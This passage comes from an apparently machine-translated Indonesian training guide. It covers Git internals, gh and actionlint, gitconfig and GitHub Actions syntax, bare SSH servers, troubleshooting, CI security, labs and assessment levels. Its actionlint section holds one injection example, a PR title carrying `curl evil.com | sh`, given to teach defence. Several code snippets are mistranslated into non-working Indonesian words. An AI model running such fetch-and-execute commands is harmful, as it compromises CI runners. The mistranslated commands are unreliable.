  - *Contoh tandingan (Ambiguitas Jalur vs Cabang):* Jika cabang dan file diberi nama `main`, `git checkout main` berpindah cabang; `git checkout -- main` memulihkan file `main` dari indeks. Selalu gunakan `--` dalam skrip untuk membedakan referensi dari jalur.
  - *Counterexample (Rebasing Public History):* Rebasing commit yang sudah digabungkan/ditarik oleh rekan satu tim membuat duplikat commit dengan OID yang berbeda, menyebabkan kekacauan penggabungan pada penarikan berikutnya.
- **SAYA. Verifikasi & Pemecahan Masalah:**
  - `git fsck --full`: Memverifikasi integritas SHA-1/SHA-256 dari setiap objek di `.git/objects/`.
  - `git reflog -n 15`: Memulihkan komitmen yatim piatu setelah `git reset --hard` yang tidak disengaja atau `HEAD` terlepas.
- **J. Penemuan & Transfer:** `git help <cmd>`, `man git-<cmd>`, `man gitcore-tutorial`, `man gitrevisions` (menjelaskan `HEAD~2`, `HEAD^2`, `A..B` vs `A...B`).

#### 7.2.2 `gh` dan Alat Validasi CI (`actionlint`)
- **SEBUAH. Masalah & Motivasi:** Mendorong YAML alur kerja yang rusak untuk memicu pelari CI jarak jauh akan membuang-buang waktu beberapa menit per iterasi, dan mengeklik UI web secara manual untuk memeriksa log pekerjaan yang gagal atau membuat PR akan merusak otomatisasi. `actionlint` menangkap sintaks alur kerja, ekspresi, dan bug shellcheck secara lokal dalam waktu <100 ms, sementara `gh` mengotomatiskan PR, menjalankan inspeksi, dan alur kerja OIDC/lingkungan dari CLI.
- **B. Identitas Perintah:**
  - `/usr/bin/gh` (GitHub CLI, Go biner).
  - `/usr/local/bin/actionlint` (linter statis Tindakan GitHub, biner Go).
- **C. Tata Bahasa Sintaks:**
  ```teks
  gh <area> <aksi> [--repo PEMILIK/REPO] [--json FIELDS --jq EXPR] [BENDERA]
  actionlint [-warna] [-shellcheck PATH] [FILES...]
  ```
- **D. Penjelasan Token demi Token:**
  ``` pesta
  gh jalankan tampilan 12345678 --log-gagal
  ```
  - `gh`: Memanggil GitHub CLI.
  - `run`: Menargetkan sumber daya yang menjalankan alur kerja Tindakan GitHub.
  - `view`: Mengambil metadata dan log untuk proses tertentu.
  - `12345678`: ID eksekusi alur kerja numerik (diperoleh dari `gh run list`).
  - `--log-failed`: Memfilter keluaran ke **hanya** log langkah yang gagal alih-alih membuang ribuan baris langkah penyiapan yang lewat.
- **E. Analisis Keputusan Teknik:**
  - *Mengapa `actionlint` di `.git/hooks/pre-commit`?* `yamllint` hanya memeriksa sintaks YAML; ia tidak dapat menangkap `${{ github.evnet.pull_request }}` (salah ketik pada properti konteks), label `runs-on` yang tidak valid, atau pemisahan kata `$VAR` yang tidak diberi tanda kutip di dalam blok `run:`. `actionlint` memvalidasi ketiganya secara statis sebelum `git push`.
- **F. Semantik Input/Output:**
  - `gh` mengautentikasi melalui `GH_TOKEN` env var (lebih disukai di CI) atau `~/.config/gh/hosts.yml` (`gh auth login` interaktif).
  - Output `gh run list --json databaseId,conclusion,headBranch --jq '.[] | select(.conclusion=="failure")'` memfilter JSON untuk otomatisasi insiden.
  - `actionlint` keluar dari `0` pada alur kerja yang bersih, `1` pada kesalahan lint/type/shellcheck.
- **G. Eksekusi & Pengamatan yang Dapat Direproduksi:**
  ```teks
  $ actionlint.github/workflows/ci.yml
  .github/workflows/ci.yml:24:13: properti "evnet" tidak didefinisikan dalam tipe objek {action: string; ...} [ekspresi]
     24 |         jika: ${{ github.evnet.pull_request }}
        |             ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
  ```
- **H. Variasi & Contoh Kontra:**
  - *Counterexample (Injeksi Ekspresi di `run:`):* Penulisan `run: echo "${{ github.event.pull_request.title }}"` memungkinkan penyerang memasukkan `"; curl evil.com | sh #` ke dalam judul PR! `actionlint` memperingatkan interpolasi konteks yang tidak tepercaya; meneruskan nilai yang tidak tepercaya melalui `env:` (`TITLE: ${{ github.event.pull_request.title }}` lalu `echo "$TITLE"`) sebagai gantinya.
- **SAYA. Verifikasi & Pemecahan Masalah:**
  - Jika `gh` gagal dengan `HTTP 403: Resource not accessible by integration` di dalam GitHub Actions, centang `permissions:` di alur kerja YAML (misalnya, `pull-requests: write` atau `id-token: write`).
- **J. Penemuan & Transfer:** `gh help`, `gh run --help`, `gh api --help`, `actionlint -h`. Pola `--json` + `--jq` ditransfer di seluruh cloud CLI modern (`aws --query`, `kubectl -o jsonpath`, `az --query`).

---

## 8. Bahasa Konfigurasi

### 8.1 `.gitconfig` (Format Konfigurasi Gaya Git INI)
- **Tujuan & Parser**: Diurai pada setiap pemanggilan `git` oleh parser gaya `config.c` INI internal Git.
- **Anatomi Tingkat Karakter**:
  1. **Judul Bagian & Subbagian**:
     - `[section]` — nama bagian (`user`, `core`, `merge`) **tidak peka huruf besar/kecil** dan hanya mengizinkan karakter alfanumerik, `-`, dan `.`.
     - `[section "subsection"]` — nama subbagian (`"origin"`, `"gitdir:~/work/"`) **peka huruf besar-kecil**, diapit tanda kutip ganda `"..."`, dan mempertahankan spasi.
  2. **Penetapan Nilai Kunci (`=`)**: `key = value` (kunci tidak peka huruf besar-kecil dan harus dimulai dengan karakter alfabet; spasi/tab di sekitar `=` diabaikan). Kunci telanjang tanpa `=` (`[core]\n\tbare`) dievaluasi sebagai boolean `true`.
  3. **Komentar & Kelanjutan Baris**: `#` atau `;` memulai komentar hingga akhir baris (kecuali di dalam `"..."`). `\` yang tertinggal melanjutkan nilai ke baris berikutnya.
  4. **Quoting & Escape**: Tanda kutip ganda `"..."` mempertahankan spasi di awal/akhir dan mendukung escape gaya C (`\"`, `\\`, `\n`, `\t`).
  5. **Tipe Data**: String, Boolean (`true`/`false`, `yes`/`no`, `on`/`off`, `1`/`0`), Integer dengan akhiran SI biner (`k` = 1024, `m` = 1024², `g` = 1024³, misalnya, `pack.windowMemory = 256m`), Jalur (`~/` diperluas menjadi `$HOME`).
- **Evaluasi Tingkat Semantik**:
  - **Prioritas Lingkup 5 Tingkat** (terendah ke tertinggi):
    1. Sistem: `/etc/gitconfig` (`--system`)
    2. Global: `~/.gitconfig` atau `$XDG_CONFIG_HOME/git/config` (`--global`)
    3. Lokal: `.git/config` (`--local`)
    4. Pohon Kerja: `.git/config.worktree` (`--worktree`, jika `extensions.worktreeConfig = true`)
    5. Lingkungan / CLI: `GIT_CONFIG_PARAMETERS` / `git -c key=val`
  - **Kemenangan Nilai Terakhir vs. Akumulasi Multinilai**: Kunci bernilai tunggal (`user.email`, `pull.rebase`) menggunakan **nilai kemenangan terakhir**. Kunci multi-nilai (`remote.origin.fetch`, `safe.directory`) **terakumulasi** di seluruh cakupan; tugas kosong (`safe.directory =`) mengatur ulang daftar akumulasi!
  - **Bersyarat Termasuk**:
    ``` ini
    [termasukJika "gitdir:~/work/"]
        jalur = ~/.gitconfig-work
    ```
    Mengevaluasi `includeIf` secara dinamis ketika `git` berjalan di dalam jalur repositori yang cocok (di akhir `/` menyiratkan `**`).
- **Validasi & Perilaku Kesalahan**: `git config --list --show-origin --show-scope` memeriksa nilai efektif dan file sumber yang tepat. Kesalahan sintaksis pada file konfigurasi apa pun menyebabkan **fail-closed** dibatalkan dengan kode keluar `128` (`fatal: bad config line N in file ...`).

### 8.2 Alur Kerja Tindakan GitHub YAML (`.github/workflows/*.yml`)
- **Tujuan & Parser**: Diurai oleh mesin alur kerja GitHub Actions (subset YAML 1.2 + evaluator ekspresi `${{ ... }}`) pada tanda terima peristiwa webhook.
- **Anatomi Tingkat Karakter**:
  1. **Indentasi & Pembatas**: Tepatnya **2 spasi** per level (tab `\t` adalah kesalahan sintaksis). Pemetaan menggunakan `key: value` (spasi wajib setelah `:`); urutan menggunakan `- ` (tanda hubung + spasi).
  2. **Perangkap `on:` YAML 1.1**: Pada parser YAML 1.1 lama (`yamllint` / PyYAML), `on` / `off` / `yes` / `no` dievaluasi sebagai boolean (`true`/`false`). Meskipun parser YAML 1.2 GitHub memperlakukan `on:` sebagai kunci string, mengutip `"on":` atau mengonfigurasi `yamllint` (`truthy: { allowed-values: ['true', 'false'], check-keys: false }`) mencegah positif palsu linter.
  3. **Pembatas Ekspresi (`${{ ... }}`)**: Tanda kurung kurawal ganda masuk ke mode ekspresi (`${{ github.ref == 'refs/heads/main' }}`). Dalam persyaratan `if:`, `${{ ... }}` bersifat opsional kecuali jika mencampurkan ekspresi dengan teks literal.
  4. **Skalar Blok Literal (`|`)**: Digunakan pada `run: |` untuk meneruskan skrip shell multi-baris kata demi kata tanpa keluar dari baris baru; `run: |-` menghapus baris baru yang tertinggal.
  5. **Aturan Kutipan**: Nilai yang dimulai dengan `*`, `{`, `[`, atau berisi `: ` atau `#` harus diberi tanda kutip (`'...'` atau `"..."`).
- **Evaluasi Tingkat Semantik**:
  - **Pemicu Peristiwa (`on:`)**: Mengontrol payload webhook mana (`push`, `pull_request`, `workflow_dispatch`, `schedule`) yang membuat instans eksekusi, difilter menurut `branches:` / `paths:`.
  - **`permissions:` dengan Hak Istimewa Terkecil**: `permissions:` tingkat atas menetapkan cakupan `GITHUB_TOKEN` untuk semua pekerjaan; menyetel `permissions:` pada `jobs.<id>` tertentu **menggantikan** (tidak digabungkan dengan) izin tingkat atas untuk pekerjaan itu!
  - **Pewarisan Lingkungan (`env:`) & `defaults:`**: `env:` dan `defaults.run` tingkat atas turun ke `jobs.<id>` dan `steps[n]`, dengan cakupan yang lebih sempit yang menggantikan kunci bernama identik.
  - **Pekerjaan DAG (`needs:`)**: Pekerjaan dijalankan secara paralel secara default; `needs: [lint, test]` menerapkan pemesanan DAG dan meneruskan `needs.<job>.outputs.<key>`.
  - **Penyematan Rantai Pasokan (`uses:`)**: `uses: actions/checkout@<40-hex-SHA> # v4` menyematkan OID komit Git yang tidak dapat diubah, bukan tag yang dapat diubah.
- **Validasi & Perilaku Kesalahan**: `actionlint` (YAML statis + ekspresi + shellcheck), `yamllint`, `act` (runner lokal). YAML yang tidak valid atau ekspresi yang tidak dapat diuraikan **fail-closed** segera pada pengiriman alur kerja sebelum runner mana pun dialokasikan.

```yaml
name: CI Pipeline
on:
  pull_request:
    branches: [main]
  push:
    branches: [main]

permissions:
  contents: read
  id-token: write   # Required for OIDC federation

jobs:
  validate:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v4
      - name: Lint YAML & Markdown
        run: |
          yamllint -s .
          actionlint
```


---

## 9. Instalasi dan Implementasi

### 9.1 Instalasi Paket (Debian/Ubuntu vs. RHEL-Family)
**Debian / Ubuntu**:

```bash
sudo apt update
sudo apt install -y git gnupg openssh-client yamllint
```

**RHEL / Rocky / AlmaLinux**:

```bash
sudo dnf install -y git-core gnupg2 openssh-clients yamllint
```


### 9.2 Pengaturan Server Bare Git secara manual melalui SSH (Tidak Perlu Forge)
Memahami cara kerja server Git menghilangkan "kotak hitam" GitHub/GitLab:
1. Buat pengguna sistem khusus dengan `git-shell` sehingga pengguna SSH tidak dapat membuka shell interaktif:
   ``` pesta
   sudo useradd -r -m -d /srv/git -s "$(perintah -v git-shell)" git
   sudo install -d -m 0700 -o git -g git /srv/git/.ssh
   sudo sentuh /srv/git/.ssh/authorized_keys
   sudo chmod 0600 /srv/git/.ssh/authorized_keys
   sudo chown git:git /srv/git/.ssh/authorized_keys
   ```
2. Batasi kunci SSH di `/srv/git/.ssh/authorized_keys` untuk menonaktifkan penerusan port/PTY:
   ```teks
   tanpa penerusan port, tanpa penerusan X11, tanpa penerusan agen, tanpa pty ssh-ed25519 AAAA... alice@workstation
   ```
3. Inisialisasi repositori kosong (tidak ada pohon yang berfungsi, izin grup bersama jika diperlukan):
   ``` pesta
   sudo -u git git init --bare --initial-branch=main /srv/git/infra-ops.git
   ```
4. Terapkan kebijakan sisi server melalui `.git/hooks/pre-receive` (`0755` yang dapat dieksekusi, dimiliki oleh `git:git`) untuk menolak dorongan paksa ke `main` atau komitmen yang tidak ditandatangani.

### 9.3 Tata Letak Repositori Operasi Rekayasa Standar

```text
infra-ops/
├── .github/workflows/ci.yml      # Automated lint, IPAM validation, ADR check
├── docs/
│   ├── adr/
│   │   ├── 0000-adr-template.md
│   │   └── 0001-use-wireguard-site-to-site.md
│   ├── topology/
│   │   └── core-network.mmd      # Mermaid source rendered in CI/MkDocs
│   ├── runbooks/
│   │   └── rb-001-bgp-failover.md
│   └── postmortems/
│       └── 2026-11-15-dns-outage.md
└── ipam/
    └── prefixes.yaml             # Authoritative CIDR allocations
```


---

## 10. Verifikasi dan Validasi

| Sasaran | Perintah Verifikasi | Keluaran Kelulusan yang Diharapkan |
| :--- | :--- | :--- |
| **Integritas Objek Git** | `git fsck --full --strict` | Keluar dari `0`, tidak ada kesalahan `missing`, `corrupt`, atau `dangling` yang menjadi perhatian. |
| **Tanda Tangan Komit (SSH/GPG)** | `git log --show-signature -1` | `Good "git" signature for <email> with ED25519 key SHA256:...` |
| **Konfigurasi & Prioritas Efektif** | `git config --list --show-origin` | Menampilkan file dan nilai yang tepat untuk `user.name`, `gpg.format`, `pull.rebase`. |
| **Sintaks Tindakan GitHub** | `actionlint` | Keluar dari `0`, tidak ada kesalahan stdout. |
| **Pemeriksaan Tumpang Tindih Awalan IPAM** | `python3 scripts/validate_ipam.py ipam/prefixes.yaml` | Keluar dari `0`, `Checked N prefixes across M VRFs: 0 overlaps`. |
| **Akses SSH Bare Repo** | `ssh -T git@git.internal` | `fatal: Interactive git shell is not enabled.` (membuktikan pembatasan `git-shell` berfungsi). |

---

## 11. Pemecahan masalah

### 11.1 Metode Diagnostik Rekayasa Terstruktur 10 Langkah
1. **Tentukan Gejalanya**: Bedakan status pohon kerja lokal vs. indeks vs. referensi lokal vs. status jarak jauh/CI.
2. **Simpan Bukti**: Sebelum menjalankan perintah destruktif (`reset --hard`, `gc`), periksa `git status` dan `git reflog` atau tar `.git/`.
3. **Periksa Identitas & Lingkungan**: Verifikasi `pwd`, `id`, `env | grep GIT_`, dan `git rev-parse --show-toplevel`.
4. **Periksa Referensi & `HEAD`**: `cat .git/HEAD` dan `git show-ref`.
5. **Periksa Indeks & Pohon Kerja**: `git status --porcelain=v2`, `git ls-files -u` (tahapan konflik yang tidak digabungkan).
6. **Verifikasi Penyimpanan Objek**: `git fsck --full`.
7. **Transportasi Jejak / Auth**: `GIT_TRACE=1 GIT_TRACE_PACKET=1 GIT_SSH_COMMAND="ssh -vvv" git fetch`.
8. **Periksa Konteks CI Runner**: Periksa OS runner, penerapan tepat SHA yang diperiksa, klaim OIDC, dan masking `env`.
9. **Isolasi Akar Penyebab**: Reproduksi secara minimal (misalnya, `git diff` terhadap basis gabungan `git merge-base HEAD origin/main`).
10. **Remediasi & Verifikasi**: Terapkan perbaikan minimal, konfirmasi dengan menjalankan ulang `git fsck` / CI, dan dokumentasikan jika bersifat sistemik.

### 11.2 Mode Kegagalan Umum & Penyelesaian Akar Penyebab

#### Mode Kegagalan 1: `HEAD` Terpisah dengan Komit "Hilang"
- **Gejala**: `HEAD detached at a1b2c3d`; setelah `git checkout main`, komitmen terbaru sepertinya hilang.
- **Akar Penyebab**: Komit dibuat saat `HEAD` menunjuk ke OID mentah, bukan referensi cabang.
- **Resolusi**:
  ``` pesta
  git reflog -n 10 # Temukan OID dari komit terakhir yang dibuat dalam keadaan terpisah
  git Branch Recover-Work <oid> # Jangkar ke referensi cabang
  git checkout pemulihan-kerja
  ```

#### Mode Kegagalan 2: Rebase / Gabungkan Konflik
- **Gejala**: `CONFLICT (content): Merge conflict in ipam/prefixes.yaml`.
- **Akar Penyebab**: Kedua cabang memodifikasi garis yang tumpang tindih sejak basis penggabungan.
- **Diagnostik & Resolusi**:
  1. Aktifkan gaya konflik `zdiff3` (`git config --global merge.conflictStyle zdiff3`) sehingga Anda melihat `<<<<<<<` (milik kami), `|||||||` (basis umum), `=======`, `>>>>>>>` (milik mereka).
  2. Periksa tahapan yang tidak digabungkan: `git ls-files -u` (tahap 1 = pangkalan, tahap 2 = milik kita, tahap 3 = milik mereka).
  3. Edit file, hapus penanda, validasi sintaksis (`yamllint`), lalu `git add <file>` dan `git rebase --continue` (atau `git commit` untuk penggabungan).

#### Mode Kegagalan 3: Ref Rusak atau File Kunci Basi
- **Gejala**: `error: cannot lock ref 'refs/heads/main': unable to resolve reference` atau `index.lock: File exists`.
- **Akar Penyebab**: Proses hilangnya daya atau terhenti memotong file ref (0 byte) atau meninggalkan file kunci.
- **Resolusi**:
  - Verifikasi tidak ada proses `git` yang aktif (`ps aux | grep git`).
  - Jika file ref berukuran 0 byte, periksa `.git/logs/refs/heads/main` untuk OID valid terakhir yang diketahui, verifikasi dengan `git cat-file -t <oid>`, dan pulihkan melalui `git update-ref refs/heads/main <oid>`.

#### Mode Kegagalan 4: OIDC Pipa CI/CD / Kegagalan Pelari
- **Gejala**: `Error: Not authorized to perform sts:AssumeRoleWithWebIdentity` di CI.
- **Akar Penyebab**: Kondisi kebijakan kepercayaan Cloud IAM `sub` mengharapkan `repo:org/app:ref:refs/heads/main`, tetapi tugas dijalankan pada `pull_request` (`refs/pull/42/merge`) atau `environment: production` (`environment:production`).
- **Resolusi**: Periksa klaim JWT yang didekodekan dalam keluaran debug dan selaraskan kondisi kebijakan kepercayaan IAM `sub` / `aud` dengan hak istimewa paling rendah.

---

## 12. Keamanan

- **Komitmen Kriptografi & Penandatanganan Tag**: Komit yang tidak ditandatangani memungkinkan siapa saja yang memiliki akses push (atau token CI yang disusupi) untuk melakukan spoofing `Author: Linus Torvalds`. Menerapkan penandatanganan SSH (`gpg.format = ssh`, `user.signingkey = ~/.ssh/id_ed25519.pub`) atau GPG dengan `commit.gpgsign = true` dan `tag.gpgsign = true`, dipadukan dengan perlindungan cabang yang memerlukan tanda tangan terverifikasi.
- **Perlindungan Cabang & Hak Istimewa Terkecil**: Larang dorongan paksa dan dorongan langsung ke `main`. Memerlukan tinjauan PR dari `CODEOWNERS` dan melewati pemeriksaan status.
- **Manajemen Rahasia**: Jangan pernah memasukkan kredensial, file `.env`, atau kunci pribadi. Jalankan pemindai rahasia pra-komit/CI (`gitleaks`, `trufflehog`). Jika sebuah rahasia dikomit, **cabut dan segera putar rahasia tersebut**—menulis ulang riwayat Git dengan `git filter-repo` tidak akan menghilangkan rahasia yang sudah diambil oleh klon atau cache.
- **Pengerasan Rantai Pasokan CI/CD (SLSA)**:
  - Sematkan tindakan pihak ketiga dengan **komit penuh SHA** (`actions/checkout@b4ffde65...`), tag yang tidak pernah bisa diubah (`@v4`), untuk mencegah serangan pembajakan tag upstream.
  - Tetapkan `permissions: read-all` atau `permissions: {}` tingkat atas dan hanya berikan izin tingkat pekerjaan minimum (`id-token: write`).
  - Isolasikan runner yang dihosting sendiri: **jangan pernah** menjalankan PR fork yang tidak tepercaya pada runner yang dihosting sendiri secara persisten dan memiliki akses jaringan ke infrastruktur internal.
- **Git `safe.directory` (CVE-2022-24765)**: Mencegah file `.git/config` berbahaya di direktori bersama mengeksekusi biner `core.fsmonitor` atau `core.sshCommand` secara sewenang-wenang ketika pengguna lain menjalankan `git status`.

---

## 13. Rekayasa Lanjutan

### 13.1 Penskalaan Monorepo: Klon Parsial, Checkout Jarang & Grafik Komit
Untuk repositori multi-gigabyte:
- **Klon Tanpa Blob**: `git clone --filter=blob:none <url>` mengunduh semua penerapan dan pohon (riwayat lengkap/kesalahan/log berfungsi) dan mengambil blob sesuai permintaan.
- **Sparse Checkout**: `git sparse-checkout init --cone && git sparse-checkout set ipam/ docs/` hanya mewujudkan direktori yang diperlukan di pohon kerja.
- **Grafik Komit & Pemeliharaan**: `git maintenance start` menjadwalkan tugas `commit-graph`, `prefetch`, dan `incremental-repack` di latar belakang, menjaga `git log --graph` dalam sub-detik.

### 13.2 Forensik Presisi: `git bisect` dan `git worktree`
- **`git bisect`**: Penelusuran biner pada penerapan DAG (`O(log N)`) untuk menentukan dengan tepat penerapan yang menyebabkan regresi. Dapat sepenuhnya otomatis: `git bisect run ./test-regression.sh`.
- **`git worktree add ../hotfix main`**: Memeriksa cabang kedua ke dalam direktori terpisah yang berbagi `.git/objects/` yang sama, menghindari `git stash` meronta-ronta saat terjadi insiden mendesak.

### 13.3 Operasi Rekayasa dalam Skala Besar
- **Catatan Keputusan Arsitektur (ADR)**: Disimpan di `docs/adr/NNNN-title.md`. Status: `Proposed` → `Accepted` → `Deprecated` / `Superseded by ADR-XXXX`. ADR yang diterima **tidak dapat diubah**; keputusan baru menciptakan ADR baru, bukan menulis ulang sejarah.
- **Manajemen Perubahan**: Kategorikan perubahan berdasarkan radius ledakan (Standar/Risiko Rendah disetujui secara otomatis melalui CI; PR normal yang ditinjau oleh rekan sejawat; Keadaan darurat dipercepat dengan rekonsiliasi PR pasca-insiden).
- **Postmortem Tanpa Cela**: Dipicu secara otomatis untuk insiden SEV1/SEV2 atau pembakaran anggaran kesalahan SLO. Struktur:
  1. Ringkasan & Dampak (durasi, pengguna/SLO yang terpengaruh)
  2. Timeline (cap waktu UTC dari log, peringatan, komitmen Git)
  3. Faktor Akar & Kontributor (teknis, proses, observabilitas)
  4. Apa yang Berjalan Baik / Apa yang Buruk
  5. Item Tindakan (tugas rekayasa nyata dengan ID terbitan Jira/Git, pemilik, dan tanggal jatuh tempo—jangan pernah "lebih berhati-hati").

---

## 14. Laboratorium Praktek

### Lab 1: Git Internal, Pemulihan Objek, dan Resolusi Konflik Rebase

1. **Tujuan Pembelajaran**: Membuat objek Git secara manual dengan perintah pemipaan, mendiagnosis dan memulihkan dari `HEAD` yang terlepas dan referensi yang rusak, serta menyelesaikan konflik rebase 3 arah menggunakan `zdiff3`.
2. **Pengetahuan yang Diperlukan**: shell Linux, komitmen/cabang Git dasar.
3. **Lingkungan yang Diperlukan**: Host atau container Linux lokal dengan `git` ≥ 2.35, `zlib`/Python 3.
4. **Topologi**: Direktori sandbox lokal `/tmp/sea-git-lab` (repo `upstream.git` kosong + klon `work/`).
5. **Rencana Pengalamatan & Penamaan**: Cabang `main`, `feat/ipam-update`; tandai `v1.0.0`.
6. **Kondisi Awal**:
   ``` pesta
   rm -rf /tmp/sea-git-lab && mkdir -p /tmp/sea-git-lab
   git init --bare --initial-branch=main /tmp/sea-git-lab/upstream.git
   git clone /tmp/sea-git-lab/upstream.git /tmp/sea-git-lab/work
   cd /tmp/sea-git-lab/work
   git config nama pengguna "Insinyur LAUT"
   git config pengguna.email "eng@sea.local"
   git config merge.conflictStyle zdiff3
   ```
7. **Tugas**:
   - **Tugas A (Plumbing)**: Membuat file `hello.txt` dengan `printf "hello\n" > hello.txt`. Hash dan tulis melalui `git hash-object -w hello.txt`, periksa dengan `git cat-file -t` dan `git cat-file -p`, lalu verifikasi header zlib mentah dengan Python (`zlib.decompress(...)`). Tahap dan komit, lalu dorong ke `origin main`.
   - **Tugas B (Konflik & Rebase)**: Buat `feat/ipam-update`, ubah `hello.txt` menjadi `"hello v2-feat\n"`, lakukan. Beralih ke `main`, ubah `hello.txt` menjadi `"hello v2-main\n"`, komit. Beralih ke `feat/ipam-update` dan jalankan `git rebase main`. Selesaikan konflik dengan mempertahankan kedua lini, `git add hello.txt`, `git rebase --continue`.
   - **Tugas C (Injeksi & Pemulihan Kesalahan)**: Menyuntikkan Kesalahan 1 & Kesalahan 2 di bawah dan memulihkan tanpa kehilangan data.
8. **Perilaku yang Diharapkan**: Riwayat linier pada `feat/ipam-update` di atas `main`; titik cabang yang dipulihkan ke OID komit yatim piatu yang sebenarnya.
9. **Perintah Verifikasi & Hasil yang Diharapkan**:
   - `git log --oneline --graph --all` menunjukkan rantai komit linier.
   - `git fsck --full` keluar dari `0` tanpa kesalahan.
10. **Skenario Kegagalan (Injeksi Kesalahan yang Disengaja)**:
    - **Kesalahan 1 (Kehilangan HEAD Terpisah)**: Jalankan `git checkout HEAD~1`, buat komit baru `"critical hotfix"`, lalu jalankan `git checkout main`. Komit sekarang tidak dapat dijangkau dari cabang mana pun.
    - **Kesalahan 2 (Referensi Nol)**: Memotong `.git/refs/heads/feat/ipam-update` (`: > .git/refs/heads/feat/ipam-update`). `git status` / `git log` gagal pada referensi itu.
11. **Panduan Mengatasi Masalah Sistematis**:
    - Untuk Kesalahan 1: Jalankan `git reflog`, identifikasi OID `"critical hotfix"`, buat `git branch hotfix <oid>`, verifikasi dengan `git log hotfix`.
    - Untuk Kesalahan 2: Periksa `.git/logs/refs/heads/feat/ipam-update` untuk menemukan OID terakhir yang valid, verifikasi keberadaan objek melalui `git cat-file -t <oid>`, pulihkan melalui `git update-ref refs/heads/feat/ipam-update <oid>`.
12. **Pembersihan dan Pemulihan**: `rm -rf /tmp/sea-git-lab`.
13. **Eksperimen Lebih Lanjut**: Inisialisasi repositori SHA-256 (`git init --object-format=sha256`) dan bandingkan struktur direktori `.git/objects/` dan panjang OID.

### Lab 2: Saluran Validasi Docs-as-Code (Topologi IPAM, ADR, dan Mermaid)

1. **Tujuan Pembelajaran**: Membangun repositori Operasi Rekayasa yang didukung Git dengan validasi tumpang tindih IPAM otomatis, pemformatan ADR, dan linting alur kerja CI.
2. **Pengetahuan yang Diperlukan**: YAML, dasar-dasar Python, subnet CIDR, Penurunan harga.
3. **Lingkungan yang Diperlukan**: Host Linux dengan `git`, `python3`, `yamllint` (opsional: `actionlint`).
4. **Topologi**: Repo Git lokal tunggal `/tmp/sea-ops-lab` dengan kait `pre-commit` yang menyimulasikan pemeriksaan CI.
5. **Rencana Pengalamatan & Penamaan**: `VRF: prod` (`10.10.0.0/16` dipecah menjadi web `10.10.1.0/24`, `10.10.2.0/24` db).
6. **Kondisi Awal**: Inisialisasi `/tmp/sea-ops-lab`, buat `ipam/prefixes.yaml`, `docs/adr/0001-vlan-segmentation.md`, dan `docs/topology/net.mmd`.
7. **Tugas**:
   - Tulis validator Python `scripts/validate_ipam.py` menggunakan stdlib `ipaddress.ip_network()` yang mengelompokkan awalan berdasarkan `vrf` dan gagal (keluar dari `1`) jika ada dua awalan di VRF yang sama tumpang tindih (`a.overlaps(b)`).
   - Instal sebagai `.git/hooks/pre-commit` (`chmod +x`).
   - Melakukan topologi IPAM, ADR, dan Mermaid yang valid.
8. **Perilaku yang Diharapkan**: Komitmen yang valid berhasil; alokasi CIDR yang tumpang tindih diblokir sebelum memasuki riwayat.
9. **Perintah Verifikasi & Hasil yang Diharapkan**: `python3 scripts/validate_ipam.py ipam/prefixes.yaml` keluar dari `0`.
10. **Skenario Kegagalan (Injeksi Kesalahan yang Disengaja)**:
    - Tambahkan `10.10.1.128/25` di bawah `VRF: prod` di `ipam/prefixes.yaml` dan coba `git commit`.
11. **Panduan Mengatasi Masalah Sistematis**: Amati penolakan pra-komitmen (`Overlap detected: 10.10.1.0/24 and 10.10.1.128/25 in VRF prod`), alokasikan `10.10.3.0/24` yang tidak tumpang tindih, pentaskan ulang, dan lakukan.
12. **Pembersihan dan Pemulihan**: `rm -rf /tmp/sea-ops-lab`.
13. **Eksperimen Lebih Lanjut**: Tambahkan alur kerja GitHub Actions `.github/workflows/ops-ci.yml` dengan `permissions: read-all` dan validasi dengan `actionlint`.

---

## 15. Penilaian (Tingkat Kompetensi 1–5)

| Tingkat | Tugas & Modalitas Penilaian | Standar Lulus |
| :--- | :--- | :--- |
| **1 — Dasar** | **Pertahanan Lisan/Tertulis**: Jelaskan perbedaan antara Git `blob`, `tree`, dan `commit`, dan mengapa cabang hanya berupa penunjuk 41 byte. Definisikan IPAM, ADR, dan postmortem yang tidak bercela. | Penjelasan akurat tanpa catatan; dengan benar menelusuri bagaimana mengubah 1 byte dalam file mengubah OID komit. |
| **2 — Operasional** | **CLI & Man-Page Discovery**: Hanya menggunakan `man git-config` dan `man git-log`, konfigurasikan gaya konflik `zdiff3` secara lokal dan format log yang menampilkan tanda tangan penerapan dan grafik. | Perintah bekerja dengan baik; pelajar menemukan tanda dari halaman `man` lokal daripada menebak-nebak. |
| **3 — Profesional** | **Audit Praktis & Konfigurasi**: Siapkan penandatanganan penerapan SSH (`gpg.format = ssh`), selesaikan konflik rebase 3 arah, dan audit `.github/workflows/ci.yml` untuk tindakan `permissions` yang terlalu luas atau tidak dipasangi pin. | Komitmen bertanda tangan terverifikasi (`git log --show-signature`), riwayat linier bersih, semua kelemahan keamanan CI teridentifikasi. |
| **4 — Lanjutan** | **Pemecahan Masalah Injeksi Kesalahan**: Mengingat repositori dengan penerapan yatim piatu `HEAD` yang terlepas, file `.git/refs/heads/*` yang rusak, dan tugas OIDC CI yang gagal, pulihkan semua data dan perbaiki alur. | Tidak ada kehilangan data, `git fsck --full` lolos, akar penyebab ketidakcocokan OIDC `sub` dijelaskan. |
| **5 — Independen** | **Proyek Arsitektur & Operasi**: Rancang repositori GitOps + Docs-as-Code multi-lingkungan (monorepo vs. polyrepo ADR, skema IPAM yang mendukung VRF, topologi Mermaid, runbook SEV1, dan templat postmortem yang tidak dapat disalahkan) dan pertahankan trade-off. | Arsitektur yang kohesif dan konsisten dengan validasi CI otomatis dan trade-off keamanan/penskalaan yang dapat dipertahankan. |

---

## 16. Referensi

- **Dokumentasi Resmi Git & Halaman Manual**:
  - `git(1)`, `gitcore-tutorial(7)`, `gitrepository-layout(5)`, `git-config(1)`, `gitformat-pack(5)`, `gitformat-index(5)` — [https://git-scm.com/docs](https://git-scm.com/docs)
  - Chacon, S., & Straub, B. *Pro Git* (Edisi ke-2nd), Bab 10: *Git Internals* — [https://git-scm.com/book/en/v2/Git-Internals-Git-Objects](https://git-scm.com/book/en/v2/Git-Internals-Git-Objects)
- **Standar & RFC**:
  - RFC 6234: *Algoritma Hash Aman AS (HMAC dan HKDF berbasis SHA dan SHA)* (definisi SHA-1 dan SHA-256)
  - RFC 4880: *Format Pesan OpenPGP* (Komitmen GPG/penandatanganan tag)
  - RFC 4251 & RFC 8709: *Arsitektur Protokol Secure Shell (SSH)* & *Algoritma Kunci Publik Ed25519 dan Ed448 untuk SSH*
